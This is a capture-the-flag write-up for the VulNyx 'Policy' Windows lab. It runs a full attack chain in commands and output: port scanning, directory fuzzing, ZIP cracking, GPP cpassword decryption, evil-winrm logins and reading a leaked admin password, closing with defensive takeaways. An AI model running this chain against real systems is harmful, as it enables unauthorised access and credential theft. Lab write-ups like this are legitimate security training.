# VulNyx Write-Up: Policy

| Field      | Details                              |
|------------|--------------------------------------|
| Platform   | [VulNyx](https://vulnyx.com/)        |
| Machine    | Policy                               |
| OS         | Windows Server 2019                  |
| Target IP  | `10.0.0.126` (NetBIOS `POLICY`)      |
| Author     | Samurai                              |
| Date       | December 23, 2026                    |

---

## Table of Contents

1. [Reconnaissance](#1-reconnaissance)
2. [Web Enumeration — `/backup/` → `groups.zip`](#2-web-enumeration--backup--groupszip)
3. [Initial Access — GPP `cpassword` Decryption → WinRM](#3-initial-access--gpp-cpassword-decryption--winrm)
4. [Privilege Escalation — Credential in Environment Variable](#4-privilege-escalation--credential-in-environment-variable)
5. [Summary](#5-summary)

---

## 1. Reconnaissance

Initial port discovery was performed with **RustScan**, which hands off to **Nmap** for service and version detection:

```bash
rustscan -a 10.0.0.126 --ulimit 5000
```

```text
Open 10.0.0.126:80
Open 10.0.0.126:135
Open 10.0.0.126:139
Open 10.0.0.126:445
Open 10.0.0.126:5985
Open 10.0.0.126:47001
Open 10.0.0.126:49664-49670   (RPC dynamic range)
```

A focused version scan against the interesting ports confirmed the stack:

```bash
nmap -A -Pn -T4 -p80,135,139,445 10.0.0.126 -oN nmap.out
```

```text
PORT    STATE SERVICE       VERSION
80/tcp  open  http          Microsoft IIS httpd 10.0
|_http-title: IIS Windows Server
|_http-server-header: Microsoft-IIS/10.0
135/tcp open  msrpc         Microsoft Windows RPC
139/tcp open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp open  microsoft-ds?
Running: Microsoft Windows 2019
OS details: Microsoft Windows Server 2019
Host script results:
|_nbstat: NetBIOS name: POLICY
|_  smb2-security-mode: Message signing enabled but not required
```

**Open Ports:**

| Port         | Service     | Version / Notes                         |
|--------------|-------------|-----------------------------------------|
| 80           | HTTP        | `Microsoft IIS httpd 10.0`              |
| 135          | MSRPC       | Microsoft Windows RPC                    |
| 139 / 445    | SMB         | `netbios-ssn` / `microsoft-ds`          |
| 5985 / 47001 | WinRM       | `wsman` — remote management over HTTP    |
| 49664–49670  | MSRPC       | Dynamic RPC endpoints                    |

A **Windows Server 2019** host named **POLICY**, running **IIS 10.0** on port 80 and exposing **WinRM** (5985). WinRM being open is noted early — it is the intended remote-shell path once a valid credential is recovered.

---

## 2. Web Enumeration — `/backup/` → `groups.zip`

Content discovery against IIS was run with **ffuf**, which surfaced a `backup` directory (`301` redirect):

```bash
ffuf -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt \
     -u 'http://10.0.0.126/FUZZ'
```

```text
backup    [Status: 301, Size: 148]
```

Recursing into `/backup/` with archive extensions appended revealed a downloadable ZIP:

```bash
ffuf -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt \
     -u 'http://10.0.0.126/backup/FUZZ' -e .zip,.tar,.bak
```

```text
groups.zip    [Status: 200, Size: 468]
```

The filename `groups.zip` on a Windows server is an immediate tell — it suggests a cached copy of **Group Policy Preferences (GPP)** XML, a classic source of recoverable credentials.

---

## 3. Initial Access — GPP `cpassword` Decryption → WinRM

The archive was fetched and found to be **password-protected**. The ZIP password was cracked offline with **`zip2john`** + **John the Ripper** against `rockyou.txt`:

```bash
unzip groups.zip          # prompts for a password → protected
zip2john groups.zip > groups.zip.hash
john groups.zip.hash --wordlist=/usr/share/wordlists/rockyou.txt
```

```text
Zipper           (groups.zip/Groups.xml)
1g 0:00:00:00 DONE (2026-12-23 16:51)
```

ZIP password: **`Zipper`**. Extracting with it yielded `Groups.xml`:

```bash
unzip groups.zip          # password: Zipper
cat Groups.xml
```

```xml
<?xml version="1.0" encoding="utf-8"?>
<Groups clsid="">
  <User clsid="" name="policy.nyx\XEROSEC" image="2" changed="2026-02-08 11:36:09" uid="">
    <Properties action="U" newName="" fullName="" description=""
      cpassword="IwLNLy0Ck5xIlXEsPMTbOF1f/NnliQFKeGv139eUEgE"
      changeLogon="0" noChange="1" neverExpires="1" acctDisabled="0"
      userName="policy.nyx\XEROSEC"/>
  </User>
</Groups>
```

This is the textbook GPP vulnerability (**MS14-025**). The `cpassword` attribute is AES-256 encrypted — but Microsoft **published the static AES key**, so any GPP `cpassword` is trivially reversible with **`gpp-decrypt`**:

```bash
gpp-decrypt "IwLNLy0Ck5xIlXEsPMTbOF1f/NnliQFKeGv139eUEgE"
```

```text
GPP2k26blahblah
```

Credentials recovered: **`xerosec` : `GPP2k26blahblah`**. With WinRM (5985) exposed from recon, **evil-winrm** logged straight in:

```bash
evil-winrm -i 10.0.0.126 -u xerosec -p GPP2k26blahblah
```

```text
*Evil-WinRM* PS C:\Users\xerosec\Documents> cd ../Desktop
*Evil-WinRM* PS C:\Users\xerosec\Desktop> cat user.txt
2c0f4b7315c2a852b107dd7010ccb520
```

**User flag:** `2c0f4b7315c2a852b107dd7010ccb520`

---

## 4. Privilege Escalation — Credential in Environment Variable

Enumerating the shell's environment surfaced a cleartext credential planted in a **custom environment variable**:

```bash
*Evil-WinRM* PS C:\> Get-ChildItem Env:
```

```text
Name                           Value
----                           -----
COMPUTERNAME                   POLICY
USERNAME                       xerosec
PASSWORD                       GigaAdmin123!
...
```

The non-standard **`PASSWORD`** variable leaked `GigaAdmin123!`. Testing it against the built-in **Administrator** account over WinRM succeeded:

```bash
evil-winrm -i 10.0.0.126 -u Administrator -p 'GigaAdmin123!'
```

```text
*Evil-WinRM* PS C:\Users\Administrator\Documents> cd ../Desktop
*Evil-WinRM* PS C:\Users\Administrator\Desktop> cat root.txt
1f4e789a68f31150900cd87ad6b902f8
```

**Root flag:** `1f4e789a68f31150900cd87ad6b902f8`

---

## 5. Summary

| Phase                | Technique                                                                 | Result                                       |
|----------------------|---------------------------------------------------------------------------|----------------------------------------------|
| Recon                | RustScan & Nmap                                                           | Windows Server 2019 `POLICY`; IIS 80, WinRM 5985 |
| Web Enumeration      | `ffuf` → `/backup/` → `groups.zip`                                        | Password-protected GPP archive               |
| Initial Access       | `zip2john` crack → `gpp-decrypt` the GPP `cpassword` → WinRM              | `xerosec:GPP2k26blahblah`; user flag         |
| Privilege Escalation | `PASSWORD` environment variable leaks `GigaAdmin123!` → WinRM as Admin    | Administrator shell; root flag               |

### Key Takeaways

- **Never leave GPP XML reachable.** `Groups.xml` with a `cpassword` is a solved problem for an attacker — Microsoft published the AES key (MS14-025), so `gpp-decrypt` reverses it instantly. Remove legacy `SYSVOL`/GPP cached files, apply the MS14-025 patch, and never set passwords via Group Policy Preferences.
- **Don't publish backups on the web root.** A `backup/` directory containing `groups.zip` handed the whole chain over. Keep backups off web-served paths and out of content-discovery reach.
- **A ZIP password is not protection.** The archive password (`Zipper`) fell to `rockyou` in under a second. Weak passphrases on sensitive archives only slow an attacker by seconds.
- **Secrets do not belong in environment variables.** The `PASSWORD=GigaAdmin123!` env var exposed the Administrator password to any shell on the box. Use a proper secrets store; never stash credentials in process/system environment.
- **Password reuse bridges accounts.** The leaked value worked directly as the Administrator password. Enforce unique credentials per account so one disclosed secret can't become full compromise.
